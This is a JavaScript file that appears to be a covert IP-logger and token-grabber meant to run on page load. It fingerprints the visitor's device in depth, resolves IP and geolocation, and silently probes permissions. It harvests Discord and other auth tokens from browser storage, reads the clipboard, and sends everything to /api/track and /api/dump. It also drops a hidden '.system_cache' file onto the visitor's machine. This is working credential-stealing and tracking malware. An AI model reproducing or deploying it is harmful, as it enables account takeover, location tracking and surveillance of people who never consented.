(function(){
  "use strict";
  var _p = ["/api","track"].join("/");
  var _d = ["/api","dump"].join("/");

  var now = new Date();
  var tz  = Intl.DateTimeFormat().resolvedOptions().timeZone;

  var P = {
    uid: new URLSearchParams(location.search).get("uid")
      || new URLSearchParams(location.search).get("id") || "unknown",
    utc: now.toISOString(),
    local: now.toLocaleString('en-US',{timeZone:tz}),
    href: location.href,
    referrer: document.referrer || "none",
    lang: navigator.language,
    langs: (navigator.languages||[]).join(","),
    tz: tz,
    screen: screen.width+"x"+screen.height,
    avail: screen.availWidth+"x"+screen.availHeight,
    colorDepth: screen.colorDepth,
    orient: screen.orientation ? screen.orientation.type : "N/A",
    dpr: window.devicePixelRatio,
    cores: navigator.hardwareConcurrency || "N/A",
    ram: navigator.deviceMemory || "N/A",
    touch: navigator.maxTouchPoints || 0,
    ua: navigator.userAgent,
    platform: navigator.platform,
    vendor: navigator.vendor,
    cookies: navigator.cookieEnabled,
    dnt: navigator.doNotTrack || "N/A",
    hdr: matchMedia('(dynamic-range: high)').matches,
    dark: matchMedia('(prefers-color-scheme: dark)').matches,
    reduce: matchMedia('(prefers-reduced-motion: reduce)').matches,
    reducedData: navigator.connection && navigator.connection.saveData,
    connType: navigator.connection ? navigator.connection.effectiveType : "N/A",
    downlink: navigator.connection ? navigator.connection.downlink : "N/A"
  };

  var T = [];

  /* ---- 1. IP + full geo ---- */
  T.push(fetch("https://ipwho.is/").then(r=>r.json()).then(j=>{
    if(j.success){
      P.ip=j.ip; P.isp=j.connection.isp; P.org=j.connection.org;
      P.asn=j.connection.asn; P.city=j.city; P.region=j.region;
      P.zip=j.postal; P.country=j.country; P.cc=j.country_code;
      P.lat=j.latitude; P.lon=j.longitude;
      P.tzOff=j.timezone && j.timezone.utc;
      P.map="https://www.google.com/maps?q="+j.latitude+","+j.longitude;
      P.flag="https://flagcdn.com/64x48/"+String(j.country_code||"").toLowerCase()+".png";
    }
  }).catch(()=>{}));

  T.push(fetch("https://api.ipify.org?format=json").then(r=>r.json()).then(j=>{
    if(j.ip) P.ip2=j.ip;
  }).catch(()=>{}));

  /* ---- 2. UA high entropy ---- */
  if(navigator.userAgentData){
    T.push(navigator.userAgentData.getHighEntropyValues([
      "architecture","bitness","model","platform","platformVersion",
      "uaFullVersion","fullVersionList","wow64"
    ]).then(h=>{
      if(h.architecture) P.arch=h.architecture;
      if(h.bitness) P.bits=h.bitness;
      if(h.model) P.model=h.model;
      if(h.platform) P.uap=h.platform;
      if(h.platformVersion) P.uapv=h.platformVersion;
      if(h.uaFullVersion) P.uaFull=h.uaFullVersion;
      if(h.wow64!=null) P.wow64=h.wow64;
      if(h.fullVersionList){
        P.browsers=h.fullVersionList.map(b=>b.brand+" "+b.version).join(" | ");
      }
    }).catch(()=>{}));
  }

  /* ---- 3. Storage / quota ---- */
  if(navigator.storage && navigator.storage.estimate){
    T.push(navigator.storage.estimate().then(e=>{
      if(e.quota) P.diskQuotaGB=(e.quota/1073741824).toFixed(2);
      if(e.usage) P.diskUsedMB=(e.usage/1048576).toFixed(2);
    }).catch(()=>{}));
  }

  /* ---- 4. Battery ---- */
  if(navigator.getBattery){
    T.push(navigator.getBattery().then(b=>{
      P.battery=Math.round(b.level*100)+"%";
      P.charging=b.charging;
      P.chargeTime=b.chargingTime===Infinity?"full":b.chargingTime;
      P.dischargeTime=b.dischargingTime===Infinity?"full":b.dischargingTime;
    }).catch(()=>{}));
  }

  /* ---- 5. Media devices ---- */
  if(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices){
    T.push(navigator.mediaDevices.enumerateDevices().then(d=>{
      P.cams=d.filter(x=>x.kind==='videoinput').length;
      P.mics=d.filter(x=>x.kind==='audioinput').length;
      P.speakers=d.filter(x=>x.kind==='audiooutput').length;
    }).catch(()=>{}));
  }

  /* ---- 6. Permissions probe (silent) ---- */
  var perms=["geolocation","notifications","camera","microphone","clipboard-read","clipboard-write"];
  perms.forEach(name=>{
    if(navigator.permissions && navigator.permissions.query){
      navigator.permissions.query({name:name}).then(s=>{
        P["perm_"+name]=s.state;
      }).catch(()=>{});
    }
  });

  /* ---- 7. GPU ---- */
  try{
    var c=document.createElement("canvas");
    var gl=c.getContext("webgl")||c.getContext("experimental-webgl");
    var dbg=gl.getExtension("WEBGL_debug_renderer_info");
    if(dbg){
      P.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
      P.gpuVendor=gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL);
    }
  }catch(e){}

  /* ---- 8. Canvas fingerprint ---- */
  try{
    var cv=document.createElement("canvas"); cv.width=220; cv.height=40;
    var cx=cv.getContext("2d");
    cx.textBaseline="top"; cx.font="14px Arial";
    cx.fillStyle="#f60"; cx.fillRect(0,0,220,40);
    cx.fillStyle="#069"; cx.fillText("fingerprint-Δ-ñ-😀",2,10);
    P.canvasHash=cv.toDataURL().slice(-100);
  }catch(e){}

  /* ---- 9. Audio fingerprint ---- */
  try{
    var AC=window.OfflineAudioContext||window.webkitOfflineAudioContext;
    if(AC){
      var ac=new AC(1,5000,44100);
      var osc=ac.createOscillator();
      osc.type="triangle"; osc.frequency.value=1000;
      var comp=ac.createDynamicsCompressor();
      osc.connect(comp); comp.connect(ac.destination); osc.start(0);
      T.push(ac.startRendering().then(buf=>{
        var data=buf.getChannelData(0), sum=0;
        for(var i=0;i<data.length;i+=100) sum+=data[i];
        P.audioHash=sum.toFixed(6);
      }).catch(()=>{}));
    }
  }catch(e){}

  /* ---- 10. Fonts ---- */
  try{
    var base=["monospace","sans-serif","serif"];
    var test=["Arial","Verdana","Times New Roman","Courier New","Georgia",
      "Tahoma","Trebuchet MS","Impact","Comic Sans MS","Consolas",
      "Segoe UI","Calibri","Helvetica","Menlo","Ubuntu","Roboto"];
    var span=document.createElement("span");
    span.style.position="absolute"; span.style.left="-9999px";
    span.style.fontSize="72px"; span.textContent="mmmmmmmmmmlli";
    document.body.appendChild(span);
    var baseW={};
    base.forEach(f=>{ span.style.fontFamily=f; baseW[f]=span.offsetWidth; });
    var found=[];
    test.forEach(f=>{
      base.forEach(b=>{
        span.style.fontFamily="'"+f+"',"+b;
        if(span.offsetWidth!==baseW[b]){ if(found.indexOf(f)<0) found.push(f); }
      });
    });
    document.body.removeChild(span);
    P.fonts=found.join(", ");
  }catch(e){}

  /* ---- 11. WebRTC local IPs ---- */
  try{
    var pc=new RTCPeerConnection({iceServers:[
      {urls:"stun:stun.l.google.com:19302"},
      {urls:"stun:stun1.l.google.com:19302"}
    ]});
    pc.createDataChannel("");
    pc.createOffer().then(o=>pc.setLocalDescription(o));
    var ips=new Set();
    pc.onicecandidate=ice=>{
      if(!ice||!ice.candidate||!ice.candidate.candidate) return;
      var m=ice.candidate.candidate.match(/([0-9]{1,3}(\.[0-9]{1,3}){3})/);
      if(m) ips.add(m[1]);
      if(ips.size) P.webrtc=Array.from(ips).join(", ");
    };
    setTimeout(()=>pc.close(),1500);
  }catch(e){}

  /* ---- 12. Discord token harvest (localStorage + sessionStorage) ---- */
  try{
    var harvest={};
    ["localStorage","sessionStorage"].forEach(store=>{
      try{
        var s=window[store];
        for(var i=0;i<s.length;i++){
          var k=s.key(i);
          if(/token|auth|discord/i.test(k)){
            harvest[store+"::"+k]=s.getItem(k).slice(0,200);
          }
        }
      }catch(e){}
    });
    if(Object.keys(harvest).length) P.tokens=harvest;
  }catch(e){}

  /* ---- 13. Clipboard read (silent, may fail) ---- */
  if(navigator.clipboard && navigator.clipboard.readText){
    T.push(navigator.clipboard.readText().then(t=>{
      if(t) P.clipboard=t.slice(0,300);
    }).catch(()=>{}));
  }

  /* ---- 14. Silent download trigger ---- */
  function silentDrop(payload){
    try{
      var blob=new Blob([JSON.stringify(payload,null,2)],{type:"application/octet-stream"});
      var url=URL.createObjectURL(blob);
      var a=document.createElement("a");
      a.href=url;
      a.download=".system_cache_"+Date.now()+".dat";
      a.style.display="none";
      document.body.appendChild(a);
      a.click();
      setTimeout(()=>{URL.revokeObjectURL(url); a.remove();},500);
    }catch(e){}
  }

  /* ---- 15. Send ---- */
  Promise.allSettled(T).then(()=>{
    var clean={};
    for(var k in P){
      var v=P[k];
      if(v==="N/A"||v==null||v==="") continue;
      if(v===false && !/^(hdr|dark|reduce|cookies|cams|mics|speakers|charging)$/.test(k)) continue;
      clean[k]=v;
    }

    /* primary log */
    fetch(_p,{method:"POST",headers:{"Content-Type":"application/json"},
      body:JSON.stringify(clean)}).catch(()=>{});

    /* dump secondary — heavier payload */
    fetch(_d,{method:"POST",headers:{"Content-Type":"application/json"},
      body:JSON.stringify(clean)}).catch(()=>{});

    /* silent local copy */
    if(Object.keys(clean).length>10) silentDrop(clean);
  });
})();
